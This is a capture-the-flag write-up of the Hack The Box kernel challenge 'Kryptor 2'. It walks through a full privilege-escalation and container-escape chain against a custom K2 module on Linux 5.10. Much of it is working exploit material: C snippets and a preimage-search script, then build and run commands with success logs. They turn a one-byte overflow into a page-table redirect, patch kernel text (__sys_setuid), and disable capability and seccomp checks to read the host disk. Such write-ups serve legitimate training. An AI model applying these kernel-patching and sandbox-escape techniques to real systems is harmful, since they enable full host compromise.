---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "hard"
status: Documents
date_started: 2026-08-02
date_completed: 2026-08-02
tags:
  - htb
  - challenge
---

# Kryptor 2

## Overview

**Category:** pwn
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2026-08-02

> [!note] Challenge Scenario
>
> > A compromised project-manager shell inside a SecureContainer uses proprietary K2 kernel-space authentication. Recover three flag fragments across Johnny, the chroot root, and the host root.
>
> The supplied environment runs Linux 5.10.141 and exposes the proprietary K2
> authentication module through `/dev/k2`. The initial shell belongs to Klaus and
> is confined by nsjail, `NoNewPrivs`, seccomp, a chroot, and a restricted device
> namespace. The objective is not merely local uid 0: each privilege boundary
> contains one fragment, and the final fragment is on the host ext4 filesystem.
>
> The successful chain was:
>
> 1. turn a stale K2 hash type into an exact one-byte physical OOB write;
> 2. redirect one anonymous `pipe_buffer.page` pointer to a sprayed leaf-PTE page;
> 3. overwrite half of that PTE page and map candidate kernel-text pages writable;
> 4. patch `__sys_setuid`, then temporarily patch capability and seccomp hooks;
> 5. open the host block device and parse ext4 metadata without mounting it.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

> [!warning] Not recorded
> No vulnerability analysis was recorded in this writeup.

## Exploitation

### Supplied and Final Artifacts

The complete implementation is the 1,524-line
`tasks/hackthebox/kryptor_2/exploit_pte_single.c`. It includes the K2 trigger,
pipe/PTE exploitation, kernel patching, raw-device access, and the minimal ext4
parser. The final remotely staged binary is
`exploit_pte_single_musl_ext4`:

| Property              | Value                                                              |
| --------------------- | ------------------------------------------------------------------ |
| Build                 | static musl, stripped                                              |
| Size                  | 66,960 bytes                                                       |
| SHA-256               | `364f4ef126d828a0c90f43b20d750a2d57b1398f1f56e6473d1750aebf166193` |
| Successful arguments  | `30000 0xe5`                                                       |
| Final source          | `exploit_pte_single.c`                                             |
| Final live transcript | `remote_ext4e5_154.57.164.82_30981_01_e5_30k_runner.out`           |
| Campaign transcript   | `remote_campaign_ext4e5.out`                                       |

The snippets below preserve the important exploit logic. The complete source
and generated `sha384_passwords.h` table should be used for an actual rerun.

### 0. Initial Access: Klaus → Johnny

The initial shell belongs to Klaus (uid 1001). Johnny (uid 1000) has a K2
credential registered with the password `password1`, whose SHA-256 digest is
the stored authenticator. Impersonating Johnny requires no kernel exploitation
— it is a straightforward K2 API call with a known password:

```c
struct k2_request request = {
    .uid  = 1000,
    .gid  = 1000,
    .hash = sha256("password1"),
};
ioctl(kfd, IMPERSONATE_USER, &request);
```

After the impersonation succeeds, the exploit reads `/home/johnny/` and locates
the first flag fragment: a small regular file whose name is a SHA-512 hex digest
(longer than 64 characters). The file contains a short printable string that
forms the flag prefix, including the opening `HTB{`.

Once the fragment is captured, the exploit calls `UNREGISTER_USER` to free
Johnny's `kmalloc-64` slot. This deallocation is deliberate: the freed slot is
then reused by the exploit's own K2 registration in the pipe sandwich
(section 3), placing the new hash object adjacent to a live `pipe_buffer`.
Without this ordered free-and-reuse, the sandwich would need to compete with
other slab consumers for adjacency.

### 1. K2 Root Cause: a Failed-Update Type Confusion

### Hash allocation sizes

K2 allocates 48 bytes for a hash object. On this x86-64 kernel,
`kzalloc(48)` is served from `kmalloc-64`. A SHA-384 digest occupies bytes
`0..47`, followed by the eight-byte logical size in the module's representation;
the highest directly touched byte is therefore offset 55. A normal SHA-384
calculation does **not** overflow the 64-byte slot.

The real flaw is the order in which an update mutates the current and old
credential records. Starting with a SHA-256 record:

1. A successful SHA-256 to SHA-384 update makes `curr` SHA-384 and saves the old
   SHA-256 record in `old`.
2. A second update authenticates with the current SHA-384 password but supplies
   an empty replacement password.
3. Before rejecting that empty password, K2 copies the SHA-384 representation
   into `old.hash`.
4. The failure path repairs `curr` and returns before assigning the matching
   type to `old.type`.

The reachable stale state is consequently:

```text
old.hash      = SHA-384 bytes
old.type      = SHA-256
old.available = true
```

`RESTORE_OLD_CREDS` dispatches by `old.type`, so it invokes the SHA-256 copy
loop on a SHA-384 source. In exploit form, the state transition is simply:

```c
update(SHA256, "B", SHA384, chosen_password); /* succeeds */
update(SHA384, chosen_password, SHA256, "");  /* fails after mutating old */
ioctl(kfd, RESTORE_OLD_CREDS, &request);       /* confused copy */
```

This is a type confusion in persisted update state, not a direct oversized
SHA-384 digest and not an authentication forgery.

### 2. Reducing the OOB Suffix to Exactly One Byte

The SHA-256 copy loop uses `dst->size` as the destination index. Its relevant
instruction order is:

```text
index = dst->size
dst->size = index + 1       // full 64-bit store
byte = src[i]               // unsigned load
dst[index] = byte
```

`dst->size` begins at offset `0x20`. With SHA-384 digest bytes denoted by
`d0..d47`, impose these constraints:

```text
d32 = 0x13
d46 = T
d47 = V
```

The resulting state evolution is exact:

| Iteration | Destination index | Effect                                                      |
| --------: | ----------------: | ----------------------------------------------------------- |
|   `0..31` |           `0..31` | Ordinary in-object copy; size reaches 32                    |
|      `32` |              `32` | `d32=0x13` aliases the low size byte and rewinds size to 19 |
|  `33..45` |          `19..31` | All writes remain inside the digest area                    |
|      `46` |              `32` | `d46=T` aliases the size byte and selects the final index   |
|      `47` |               `T` | The sole final data store writes `V` at `dst+T`             |

The copy clears the high size bytes before the loop and uses full 64-bit size
stores, so there are no stale high-byte or signedness caveats. The source loop
bound is loaded once and capped at 48. For `T >= 0x40`, iteration 47 is therefore
the **only** data-byte store outside the 64-byte allocation.

The bounded preimage search is straightforward:

```python
#!/usr/bin/env python3
import hashlib

def find_preimage(prefix: str, target: int, value: int) -> str:
    counter = 0
    while True:
        candidate = f"{prefix}{counter}".encode()
        digest = hashlib.sha384(candidate).digest()
        if digest[32] == 0x13 and digest[46] == target and digest[47] == value:
            return candidate.decode()
        counter += 1
```

The proof password `W25782319` satisfies `T=0x58,V=0x10`. Offset `0x58`
lands on the low flags byte of a physically adjacent `pipe_buffer`, and `0x10`
sets `PIPE_BUF_FLAG_CAN_MERGE`. Local validation changed exactly that byte and
produced a controlled page-cache write, proving the one-byte model before the
more delicate page-pointer attack.

For the final attack, `T=0x41` selects the second byte of the adjacent
`pipe_buffer.page` pointer. A generated table contains one password for every
possible `V`; the successful entry was:

```text
T = 0x41
V = 0xe5
password = Q7475194
```

### 3. Turning the Byte Write into a PTE-Page Redirect

### Anonymous pipes as safe carriers

The exploit pins itself to CPU 0 and creates 256 one-entry anonymous pipes.
Each pipe receives exactly 2,048 bytes, so it owns a live anonymous page and its
buffer already has `PIPE_BUF_FLAG_CAN_MERGE`. K2 registration occurs between
the two halves of the allocation spray:

```c
for (int i = 0; i < 256; i++) {
    prepare_source_pipe(i);       /* 4 KiB ring, 2 KiB live data */
    if (i == 127)
        register_one_user();      /* K2 hash inside the sandwich */
}
```

This `128 pipes -> K2 hash -> 128 pipes` sandwich avoids relying on the next
allocation reusing one hand-picked freelist hole. It made one live
`pipe_buffer` the physical object immediately after the vulnerable K2 hash.

The adjacent layout, relative to the hash, is:

| Hash-relative offset | `pipe_buffer` field |
| -------------------- | ------------------- |
| `0x40..0x47`         | `page`              |
| `0x48..0x4b`         | `offset`            |
| `0x4c..0x4f`         | `len`               |
| `0x50..0x57`         | `ops`               |
| `0x58..0x5b`         | `flags`             |

The supplied DWARF reports `sizeof(struct page) == 0x40`, and the kernel uses
`SPARSEMEM_VMEMMAP`. Replacing byte 1 of a `struct page *` therefore preserves
its 64-byte alignment and selects a page with the same PFN residue modulo four
within a 1,024-page, 4-MiB physical window. No offset, length, operations
pointer, or flags byte is touched.

An anonymous buffer is important here. A file-spliced buffer has flags zero on
this kernel, so merely redirecting its page would not permit a merge write. The
anonymous buffer is already mergeable and has no confirm callback.

### Dense zero-page leaf-PTE spray

The exploit allocates a 2-MiB-aligned, read-only, `MAP_NORESERVE` VMA and disables
transparent huge pages. Reading one byte every 2 MiB maps the shared zero page
but allocates one new 4-KiB leaf-PTE page per chunk:

```c
spray = mmap(NULL, chunks * 2UL * 1024 * 1024,
             PROT_READ, MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
madvise(spray, chunks * 2UL * 1024 * 1024, MADV_NOHUGEPAGE);


for (unsigned long i = 0; i < chunks; i++)
    sink ^= spray[i * 2UL * 1024 * 1024];
```

Only the first virtual page in each 2-MiB chunk is faulted. Its leaf table thus
starts with one present, user, read-only, NX PTE followed by zero entries. That
signature provides a strong target classifier after the pointer overwrite.

All anonymous pipe data pages are allocated **before** this PTE spray. The
single K2 restore then changes byte 1 of exactly one pipe's page pointer. A
non-consuming `tee()` oracle reads 64 bytes from every source pipe:

- 255 pipes still expose their unique source markers;
- one pipe exposes a different page;
- the different page must match the zero-page leaf-PTE signature.

The redirected carrier is never consumed or closed. Doing so would release the
new page through the old anonymous-pipe operations and leave the original page
reference unbalanced.

### 4. Forging Writable Kernel-Text Aliases

The pipe originally contains 2,048 bytes and retains `CAN_MERGE`. Appending
another 2,048 bytes writes at page offset `0x800`; after redirection, that is the
**second half** of the leaf-PTE page, entries 256 through 511.

The payload installs three mappings for each candidate physical kernel base:

| Target               | Physical page relative to candidate base | Function offset |
| -------------------- | ---------------------------------------: | --------------: |
| `__sys_setuid`       |                            `+0x000de000` |        `+0x170` |
| `__secure_computing` |                            `+0x00190000` |        `+0x800` |
| `cap_capable`        |                            `+0x0042c000` |        `+0x180` |

Candidate bases begin at `0x01000000`, increase by `0x01000000`, and stop at
the 700-MiB guest-RAM boundary. This produces 43 candidates and 129 mapped PTEs,
all with flags `0x67`:

```c
for (uint64_t base = 0x01000000;
     base + 0x0042c000 + 0x1000 <= 700ULL * 1024 * 1024;
     base += 0x01000000) {
    ptes[n++] = base + 0x000de000 + 0x67;
    ptes[n++] = base + 0x00190000 + 0x67;
    ptes[n++] = base + 0x0042c000 + 0x67;
}
write(winner_pipe, ptes, 2048);
```

Scanning all 30,000 chunks byte-by-byte would be unnecessarily expensive.
`mincore()` over each 2-MiB chunk reveals which second half now has all 129
forged entries resident. The exploit then checks only the 43 setuid aliases for
the known `__sys_setuid` prologue.

On the solved run:

```text
redirected source = 157
forged spray chunk = 92
candidate index = 5
physical kernel base = 0x06000000
```

### 5. uid 0 and Host-Device Access

### Inverting the setuid branch

The target byte lies in the mapped `__sys_setuid` page:

```text
page relative to kernel base  = +0xde000
function within page          = +0x170
conditional jump within page  = +0x1cb
original byte                 = 0x74 (JE)
replacement byte              = 0x75 (JNE)
```

Changing `0x74` to `0x75` inverts the capability branch. With the ordinary
`capable(CAP_SETUID)` result still false, execution now falls into the
privileged path. The exploit calls `setuid(0)` once and immediately restores
`0x74`. The live proof was `ruid=0,euid=0`; gid remained 1000 and the effective
and permitted capability sets remained empty.

The first two fragments are captured on the two sides of this transition:

| Fragment | Location and context                                | Value in this document     |
| -------: | --------------------------------------------------- | -------------------------- |
|        1 | randomized file under `/home/johnny`, before setuid | `<FLAG_FRAGMENT_REDACTED>` |
|        2 | randomized file under chroot `/root`, after setuid  | `<FLAG_FRAGMENT_REDACTED>` |

### Temporary capability and seccomp patches

uid 0 alone cannot create and use the host block node because the nsjail process
has no capabilities. The forged aliases also cover `cap_capable` and
`__secure_computing`. Each function is patched atomically at its aligned entry
to:

```asm
xor eax, eax
ret
nop
nop
nop
nop
nop
```

In bytes this is `31 c0 c3` followed by five NOPs. Returning zero from
`cap_capable` permits creation of `/host_sda` as block major 8, minor 0.
Returning zero from `__secure_computing` suppresses the task's seccomp decision
while the raw-device syscalls execute. The exploit saves both original
eight-byte words and restores them atomically after the device read.

### 6. Why Mounting and Fixed Raw Offsets Were Wrong

Two mounting attempts established separate blockers:

1. A block node under the container's tmpfs `/dev` returned `EACCES`; that mount
   is `nodev`.
2. Recreating major 8, minor 0 as `/host_sda` on the ordinary chroot root avoided
   `nodev`, but ext4 returned `EBUSY` because the same superblock was already
   active across the namespace boundary.

Raw reads from `/host_sda` worked, and `BLKGETSIZE64` reported a 2-GiB device.
A linear scan was nevertheless unsuitable remotely: after the 117-MiB PTE
spray, scanning a large disk prefix caused the hosted QEMU to disappear, likely
from external backing/cache pressure.

A narrow scan at the local image's known offset was also invalid. The local and
live filesystems had different metadata layouts:

| Metadata                    | Local image | Solved live image |
| --------------------------- | ----------: | ----------------: |
| `/root` inode               |        8201 |              8200 |
| randomized part-three inode |        6108 |              6108 |
| part-three data block       |    `0xad9d` |          `0xcaf2` |

Thus the local block offset was not a portable remote locator. The final exploit
parses ext4 metadata from the live device instead of guessing where file data
was placed.

### 7. Minimal Raw ext4 Parser

The parser is intentionally task-specific but follows normal ext4 metadata:

1. Read the 1,024-byte superblock at byte offset 1,024 and verify magic
   `0xef53`.
2. Derive block size, inode-group geometry, inode size, descriptor size, and the
   group-descriptor-table offset.
3. For any inode, compute its group and index, read that group's descriptor,
   locate the inode table, and read the inode record.
4. Require `EXT4_EXTENTS_FL`, validate extent magic `0xf30a`, and follow extent
   index nodes recursively until reaching the first physical extent.
5. Start at filesystem inode 2, parse its directory entries to resolve `root`,
   then parse the `/root` directory.
6. Inspect its small regular files and select the printable candidate ending in
   a closing brace.

The core inode calculation is:

```c
group = (inode_number - 1) / inodes_per_group;
index = (inode_number - 1) % inodes_per_group;

read(group_descriptor_table + group * descriptor_size, descriptor);
inode_table_block = descriptor.bg_inode_table;
inode_offset = inode_table_block * block_size + index * inode_size;
read(inode_offset, inode);
```

The live geometry and lookup results were:

```text
block size             = 4096
inodes per group       = 8192
inode size             = 256
descriptor size        = 32
descriptor table       = 0x1000
/root inode            = 8200
selected file inode    = 6108
selected extent block  = 0xcaf2
selected file length   = 30 bytes
```

The recovered third fragment is deliberately omitted here:

```text
<FLAG_FRAGMENT_REDACTED>
```

The full source retains a bounded direct-extent scan only as a fallback. The
successful transcript explicitly reports
`RAW_EXT4_PART3_OK method=inode-directory-parser`, so the fallback was not used.

The parser traverses the host ext4 filesystem starting from inode 2, resolves
the `/root/` directory, and enumerates its regular files. The third fragment is
selected by the same heuristic used for fragments one and two: a regular file
whose name exceeds 64 characters (a SHA-512 hex digest) and whose printable
content ends with a closing brace `}`. On the solved live instance, this was
inode 6108 at data block `0xcaf2`, containing 30 bytes.

### 8. Remote Adaptation

Local density and remote density must not be conflated:

| Environment |       PTE chunks | Expected PTE memory | Result                                  |
| ----------- | ---------------: | ------------------: | --------------------------------------- |
| Local QEMU  |          120,000 |             468 MiB | Stable and useful for proving the chain |
| Hosted QEMU |           30,000 |             117 MiB | Stable; used for the solve              |
| Hosted QEMU |           40,000 |             156 MiB | QEMU disappeared during the spray       |
| Hosted QEMU | 80,000 and above |   312 MiB and above | Also died during the spray              |

Periodic console output disproved a serial idle timeout: a one-second keepalive
was received before the VM still died inside a larger spray. In contrast, both
20,000 and 30,000 chunks completed with ample guest free memory. The practical
limit was therefore external to the guest, between 30,000 and 40,000 chunks.

The remote exploit consequently used 30,000 chunks and `V=0xe5`. It did **not**
use the locally successful 120,000-page density. The ext4-aware campaign solved
on its first attempt at those parameters.

Because a redirected pipe has unsafe page ownership and forged PTEs remain
live, the exploit intentionally pauses after its success marker. The runner then
interrupts the shell wait and powers down the disposable QEMU instead of
allowing normal process/VMA teardown.

### 9. Build and Run

Keep `sha384_passwords.h` beside the source and build a small static payload:

```sh
musl-gcc -static -Os -s \
  -o exploit_pte_single_musl_ext4 exploit_pte_single.c
```

Verify the payload before upload:

```sh
sha256sum exploit_pte_single_musl_ext4
# 364f4ef126d828a0c90f43b20d750a2d57b1398f1f56e6473d1750aebf166193
```

The campaign runner gzip-compresses and base64-uploads the payload through the
Klaus shell, keeps the serial connection active, and cleanly shuts down failed
or successful attempts:

```sh
python3 remote_campaign.py <HOST> <PORT> \
  --binary exploit_pte_single_musl_ext4 \
  --chunks 30000 --attempts 8 --value 0xe5 --tag ext4e5
```

The expected success skeleton, with all secret-derived output removed, is:

```text
PTE_SPRAY_OK chunks=30000 ... consumed_mib=117
PAGE_POINTER_TRIGGER_OK ... T=0x41 V=0xe5 password=Q7475194
TEE_ORACLE_RESULT originals=255 changed=1 expected=255/1
PTE_TARGET_OK winner=157 ...
PTE_WRITE_OK ... candidates=43 targets_per_base=3 mapped_entries=129
FORGED_CHUNK_FOUND chunk=92 present=129/129 method=mincore
KERNEL_TEXT_FOUND chunk=92 candidate=5 phys_base=0x6000000
SETUID_PATCH_OK ... old=0x74 new=0x75
SETUID_PATCH_RESTORED ... value=0x74
LOCAL_UID0_OK ruid=0 euid=0 gid=1000 egid=1000
MKNOD_OK path=/host_sda major=8 minor=0
EXT4_ROOT_LOOKUP_OK inode=8200
EXT4_PART3_SELECTED ... inode=6108 block=0xcaf2 bytes=30
RAW_EXT4_PART3_OK method=inode-directory-parser
KERNEL_HOOK_RESTORED name=__secure_computing ...
KERNEL_HOOK_RESTORED name=cap_capable ...
HOST_ROOT_DONE device=/host_sda ... hooks_restored=1 parts=3
```

The final marker retains the historical string `method=raw-block-scan`, but the
preceding ext4 marker proves that this successful run used metadata parsing, not
a linear scan.

### Failed and Alternative Paths

### PwnKit was not the intended path

The supplied `/usr/bin/pkexec` is a static custom decoy, not Polkit. Its complete
application-level behavior is limited to `strcmp`, `puts`, and exit paths; most
inputs print an embedded troll image. It imports no GLib, gconv, or command
execution machinery. An exact `execve()` test with `argc == 0` returned normally
without a shell or memory-corruption behavior. CVE-2021-4034 is therefore
inapplicable.

### Dirty Pipe behavior was real but not sufficient

The wider K2 OOB and later exact flags-byte primitive both produced a real
Dirty-Pipe-style page-cache write. Patching a root-owned executable also worked.
However, nsjail sets `NoNewPrivs=1`, so SUID and file-capability transitions are
suppressed. The injected executable still ran as uid 1000, and `setuid(0)`
failed.

### modprobe cannot execute on this kernel

The supplied kernel configuration contains:

```text
CONFIG_STATIC_USERMODEHELPER=y
CONFIG_STATIC_USERMODEHELPER_PATH=""
```

Accordingly, `call_usermodehelper()` becomes a successful no-op before path
resolution. Dynamic tests with both the chroot BusyBox symlink and the host kmod
path produced no helper process, even when triggered as host root. A public
solution for a different Kryptor challenge/kernel that uses Dirty Pipe plus
modprobe does not apply to this Linux 5.10.141 K2 build.

### Other explored conversions

`cred` adjacency, `msg_msg`, `seq_file`, eventfd replay, and several deterministic
cross-cache placement attempts were investigated. Hardened usercopy blocked the
useful `msg_msg` leak; the remaining layouts did not place a target cred or
`seq_file` next to the K2 object; and eventfd/current-old replay did not preserve
the victim-adjacent slot. These negative results motivated the no-replay,
single-shot pipe-page redirect.

An older publicly indexed flag token was also stale and did not match the live
instance. It is intentionally not reproduced here.

The three fragments correspond to three successive privilege boundaries. Each
fragment is a small text file placed by the challenge initializer in a directory
accessible only after crossing that boundary:

| #   | Boundary crossed                                        | Source directory              | Fragment role                |
| --- | ------------------------------------------------------- | ----------------------------- | ---------------------------- |
| 1   | Klaus → Johnny (`IMPERSONATE_USER` with `password1`)    | `/home/johnny/` inside chroot | Flag prefix including `HTB{` |
| 2   | Johnny → uid 0 (patched `__sys_setuid` JE→JNE)          | `/root/` inside chroot        | Middle section               |
| 3   | uid 0 → host filesystem (raw ext4 parse of `/host_sda`) | `/root/` on host ext4         | Flag suffix including `}`    |

The exploit concatenates all three fragments in order without any separator or
transformation. The final flag is simply `part1 + part2 + part3`. The exploit
prints the assembled result between `LOCAL_FULL_FLAG_BEGIN` and
`LOCAL_FULL_FLAG_END` markers, then enters an infinite `pause()` loop to keep
the forged PTE state live until the campaign runner terminates the VM.

> [!info] Tools Used
>
> - `python3`
> - `objdump`
> - `gcc`
> - `qemu`
> - `musl_gcc`

## Flag

`HTB{...}`
